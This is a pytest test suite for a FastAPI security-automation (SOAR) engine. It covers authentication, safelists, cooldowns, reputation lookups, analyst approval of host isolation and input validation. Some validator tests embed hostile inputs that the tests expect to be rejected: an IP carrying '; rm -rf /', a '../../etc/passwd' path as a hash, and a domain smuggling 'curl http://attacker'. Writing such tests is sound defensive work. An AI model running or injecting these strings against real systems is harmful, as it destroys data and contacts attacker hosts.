import time
import pytest
from fastapi.testclient import TestClient

from app import config, main
from app.engine import SOAREngine
from app.threat_intel import EICAR_SHA256


@pytest.fixture(autouse=True)
def isolated_engine(tmp_path, monkeypatch):
    db_file = str(tmp_path / "test_soar.db")
    log_file = str(tmp_path / "test_audit.jsonl")
    monkeypatch.setattr(config, "DRY_RUN", True)
    monkeypatch.setattr(config, "API_KEY", "test-secret-key")
    monkeypatch.setattr(config, "AUTO_UNBAN_SECONDS", 30)
    monkeypatch.setattr(config, "APPROVAL_REQUIRED_PLAYBOOKS", {"isolate_host"})
    monkeypatch.setattr(config, "ABUSEIPDB_API_KEY", "")
    monkeypatch.setattr(config, "VIRUSTOTAL_API_KEY", "")

    test_engine = SOAREngine(db_path=db_file, audit_log_path=log_file)
    monkeypatch.setattr(main, "engine", test_engine)
    return test_engine


@pytest.fixture
def client():
    return TestClient(main.app)


HEADERS = {"X-API-Key": "test-secret-key"}


def test_health_endpoint(client):
    res = client.get("/health")
    assert res.status_code == 200
    body = res.json()
    assert body["status"] == "ok"
    assert body["dry_run"] is True
    assert "isolate_host" in body["approval_required"]


def test_rejects_unauthorized_webhook_requests(client):
    res = client.post(
        "/webhook/alert",
        json={"category": "brute_force", "severity": 10, "src_ip": "203.0.113.50"},
    )
    assert res.status_code == 401


def test_safelist_guardrail_protects_gateway(client):
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={"category": "brute_force", "severity": 10, "src_ip": "192.168.1.1"},
    )
    assert res.status_code == 200
    assert res.json()["status"] == "blocked_by_safelist"


def test_low_severity_alert_ignored(client):
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={"category": "brute_force", "severity": 3, "src_ip": "203.0.113.55"},
    )
    assert res.status_code == 200
    assert res.json()["status"] == "ignored_low_severity"


def test_block_ip_and_cooldown_deduplication(client):
    payload = {"category": "brute_force", "severity": 10, "src_ip": "203.0.113.45"}
    first = client.post("/webhook/alert", headers=HEADERS, json=payload)
    assert first.status_code == 200
    assert first.json()["status"] == "executed"

    second = client.post("/webhook/alert", headers=HEADERS, json=payload)
    assert second.status_code == 200
    assert second.json()["status"] == "suppressed_cooldown"


def test_skips_blocking_low_reputation_ip(client, monkeypatch):
    monkeypatch.setattr(
        main.engine,
        "_check_reputation",
        lambda ip: {"score": 12, "malicious": False, "source": "AbuseIPDB"},
    )
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={"category": "port_scan", "severity": 8, "src_ip": "198.51.100.10"},
    )
    assert res.status_code == 200
    assert res.json()["status"] == "suppressed_low_reputation"


def test_critical_playbook_queues_for_human_approval(client):
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "ransomware_behavior",
            "severity": 12,
            "src_ip": "198.51.100.77",
            "host_ip": "10.0.20.14",
            "description": "Suspicious mass encryption",
        },
    )
    assert res.status_code == 200
    body = res.json()
    assert body["status"] == "pending_approval"
    assert body["approval_id"].startswith("APR-")

    state = client.get("/api/state").json()
    assert len(state["pending_approvals"]) == 1
    assert len(state["active_containments"]) == 0


def test_analyst_approve_executes_isolation_and_manual_unblock(client):
    queued = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "malware_detected",
            "severity": 11,
            "host_ip": "10.0.20.22",
        },
    ).json()
    approval_id = queued["approval_id"]

    approved = client.post(
        f"/api/approvals/{approval_id}/approve",
        headers=HEADERS,
    )
    assert approved.status_code == 200
    assert approved.json()["status"] == "approved_and_executed"
    assert approved.json()["target"] == "10.0.20.22"

    unblocked = client.post("/api/unblock/10.0.20.22", headers=HEADERS)
    assert unblocked.status_code == 200
    assert unblocked.json()["status"] == "unblocked"


def test_analyst_reject_cancels_queued_isolation(client):
    queued = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "ransomware_behavior",
            "severity": 12,
            "host_ip": "10.0.20.99",
        },
    ).json()
    approval_id = queued["approval_id"]

    rejected = client.post(
        f"/api/approvals/{approval_id}/reject",
        headers=HEADERS,
    )
    assert rejected.status_code == 200
    assert rejected.json()["status"] == "rejected"

    state = client.get("/api/state").json()
    assert len(state["pending_approvals"]) == 0
    assert len(state["active_containments"]) == 0


def test_auto_unban_sweeper_releases_expired_blocks(client, monkeypatch):
    monkeypatch.setattr(config, "AUTO_UNBAN_SECONDS", 1)
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={"category": "brute_force", "severity": 10, "src_ip": "203.0.113.88"},
    )
    assert res.status_code == 200
    time.sleep(1.1)
    released = main.engine.sweep_expired()
    assert len(released) == 1
    assert released[0]["target"] == "203.0.113.88"


def test_command_injection_rejected_by_ip_validator(client):
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "brute_force",
            "severity": 10,
            "src_ip": "203.0.113.10; rm -rf /",
        },
    )
    assert res.status_code == 422


def test_virustotal_sha256_enrichment_attaches_to_approval(client):
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "malware_detected",
            "severity": 12,
            "host_ip": "10.0.20.31",
            "file_hash": EICAR_SHA256,
            "description": "Suspicious binary dropped in Temp",
        },
    )
    assert res.status_code == 200
    body = res.json()
    assert body["status"] == "pending_approval"
    assert "VT SHA256: 58/72" in body["intel_summary"]


def test_virustotal_clean_hash_suppresses_false_positive_isolation(client):
    clean_sha256 = "0" * 64
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "malware_detected",
            "severity": 10,
            "host_ip": "10.0.20.44",
            "file_hash": clean_sha256,
        },
    )
    assert res.status_code == 200
    assert res.json()["status"] == "suppressed_clean_indicators"


def test_virustotal_domain_enrichment_corroborates_c2_block(client):
    # Even with a low-reputation IP (.10), a malicious VT domain corroborates C2 containment
    res = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "c2_communication",
            "severity": 10,
            "src_ip": "198.51.100.10",
            "domain": "c2-evil-beacon.example",
        },
    )
    assert res.status_code == 200
    body = res.json()
    assert body["status"] == "executed"
    assert "VT Domain [c2-evil-beacon.example]: 14/90" in body["intel_summary"]


def test_invalid_sha256_or_domain_rejected_with_422(client):
    bad_hash = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "malware_detected",
            "severity": 10,
            "host_ip": "10.0.20.50",
            "file_hash": "../../etc/passwd",
        },
    )
    assert bad_hash.status_code == 422

    bad_domain = client.post(
        "/webhook/alert",
        headers=HEADERS,
        json={
            "category": "c2_communication",
            "severity": 10,
            "src_ip": "203.0.113.77",
            "domain": "evil.com; curl http://attacker",
        },
    )
    assert bad_domain.status_code == 422
